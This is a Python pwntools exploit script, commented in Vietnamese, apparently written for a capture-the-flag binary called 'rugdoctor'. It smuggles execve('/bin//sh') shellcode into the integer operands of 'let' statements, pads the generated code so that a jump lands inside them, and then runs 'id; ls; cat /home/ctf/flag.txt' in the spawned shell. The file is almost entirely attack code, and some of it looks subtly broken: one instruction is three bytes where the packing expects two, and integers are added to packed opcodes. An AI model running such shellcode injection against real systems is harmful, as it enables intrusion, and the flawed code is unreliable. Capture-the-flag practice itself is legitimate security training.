from pwn import *
import struct

context.arch = 'amd64'

# Hàm chuyển opcode thành số thập phân để gửi cho 'let'
# Mỗi lệnh sẽ là: 2 byte opcode + \xeb\x02 (nhảy qua 2 byte rác của lệnh tiếp theo)
def c(code):
    if len(code) == 1: code += b"\x90" # NOP nếu chỉ có 1 byte
    # Đóng gói thành 4 byte: [Opcode][Opcode][EB][02]
    # Sau đó chuyển sang số nguyên có dấu (vì strtol đọc signed int)
    return struct.unpack("<i", code + b"\xeb\x02")[0]

# --- BƯỚC 1: SHELLCODE ---
# R12 là thanh ghi an toàn nhất vì nó là đích của lệnh 'let' trong binary này
# Khi 'let $A val' chạy, nó thực hiện: mov r12d, val (đồng thời xóa 32-bit cao của r12)
code = [
    c(b"\x31\xff"), # xor edi, edi (Tắt alarm)
    c(b"\x31\xc0"), # xor eax, eax
    c(b"\xb0\x25"), # mov al, 37 (sys_alarm)
    c(b"\x0f\x05"), # syscall

    c(b"\x45\x31\xe4"), # xor r12d, r12d (Lưu ý: lệnh này 3 byte, ta dùng xor r12, r12)
    # Sửa lại: Dùng lệnh 2 byte
    c(b"\x31\xc0"), # xor eax, eax
    c(b"\x50"),     # push rax (Null terminator cho chuỗi /bin/sh)
    
    # Đưa "//sh" (0x68732f2f) vào r12d và push
    c(b"\x41\xbc") + 0x68732f2f, # Đây là mẹo: nạp trực tiếp vào r12d
    c(b"\x41\x54"), # push r12
    
    # Đưa "/bin" (0x6e69622f) vào r12d và push
    c(b"\x41\xbc") + 0x6e69622f, 
    c(b"\x41\x54"), # push r12

    c(b"\x54\x5f"), # push rsp; pop rdi (rdi trỏ vào "/bin//sh")
    c(b"\x31\xf6"), # xor esi, esi
    c(b"\x31\xd2"), # xor edx, edx
    c(b"\xb0\x3b"), # mov al, 59 (execve)
    c(b"\x0f\x05"), # syscall
]

# --- BƯỚC 2: TÍNH TOÁN PADDING CHUẨN ---
# JIT buffer bắt đầu với 3 byte (\x48\x31\xc0)
# Mỗi lệnh 'let' tốn 6 byte.
# Chúng ta muốn nhảy vào byte thứ 5 của buffer (byte đầu tiên của immediate lệnh let đầu tiên)
# Công thức: size_at_endif % 65536 = 5

code_lines = []
for val in code:
    code_lines.append(f"let $A {val}")

# Kích thước hiện tại: 3 + (len * 6)
# Thêm lệnh 'if' để lấy điểm dừng
code_lines.append("let $A 0") # +6
code_lines.append("if $A")    # +5 (đến chỗ ghi offset)

current_size = 3 + (len(code) * 6) + 6 + 5
# Mục tiêu: đạt 65541 byte
padding_needed = 65541 - current_size - 4 # Trừ 4 byte offset

num_lets = padding_needed // 6
for _ in range(num_lets):
    code_lines.append("let $A 0")

if (padding_needed % 6) == 3:
    code_lines.append("letv $A $A")

code_lines.append("endif")
payload = "\n".join(code_lines) + "\n"

# --- BƯỚC 3: GỬI VÀ NHẬN SHELL ---
p = process("./rugdoctor")
p.recvuntil(b"GO\n")

# Gửi payload
p.send(payload.encode())

# Gửi EOF để kết thúc vòng lặp fgets trong C
p.shutdown('send') 

# Kiểm tra xem có shell không bằng cách gửi lệnh ls
p.sendline(b"id; ls; cat /home/ctf/flag.txt")

p.interactive()